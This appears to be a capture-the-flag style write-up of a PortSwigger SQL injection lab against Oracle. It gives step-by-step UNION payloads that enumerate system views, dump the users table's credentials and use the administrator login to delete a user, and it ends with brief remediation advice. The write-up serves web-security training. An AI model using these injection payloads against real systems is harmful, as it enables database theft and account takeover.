# Lab: SQL Injection Attack, Listing the Database Contents on Oracle

**Category:** SQL Injection
**Difficulty:** Practitioner
**Lab link:** [SQL injection attack, listing the database contents on Oracle](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-oracle)

## Overview

The product category filter is vulnerable to SQL injection. Using a UNION attack on Oracle-specific system views, the full user table can be enumerated and administrator credentials extracted to log in and delete carlos.

## Key Concepts

- **Oracle system views:** Unlike non-Oracle databases that use `information_schema`, Oracle uses `all_tables` and `all_tab_columns` to list tables and columns respectively.
- **Randomised table/column names:** The lab randomises the users table and column names (e.g. `USERS_ABCDEF`, `USERNAME_XYZABC`, `PASSWORD_DEFGHI`) — enumeration is required each time.

## Oracle Reference

| Purpose | View | Key Column |
|---------|------|------------|
| List tables | `all_tables` | `table_name` |
| List columns | `all_tab_columns` | `column_name`, `table_name` |
| Dummy FROM | `dual` | — |

## Attack Flow

### Step 1 — Confirm 2 columns

```
/filter?category=' UNION SELECT NULL,NULL FROM dual--
```

### Step 2 — List all tables

```
/filter?category=' UNION SELECT table_name,NULL FROM all_tables--
```

Identify the users table (e.g. `USERS_ABCDEF`).

### Step 3 — List columns in the users table

```
/filter?category=' UNION SELECT column_name,NULL FROM all_tab_columns WHERE table_name='USERS_ABCDEF'--
```

Note: use `all_tab_columns`, not `all_columns` (which doesn't exist in Oracle).

Identify the username and password column names (e.g. `USERNAME_MTQKKB`, `PASSWORD_JJTYEZ`).

### Step 4 — Dump credentials

```
/filter?category=' UNION SELECT USERNAME_MTQKKB,PASSWORD_JJTYEZ FROM USERS_ABCDEF--
```

### Step 5 — Log in as administrator and delete carlos

Use the administrator's password to log in at `/login`, navigate to `/admin`, and delete carlos.

## Remediation

- Use parameterised queries.
- Restrict database user permissions — no access to `all_tables` or `all_tab_columns`.
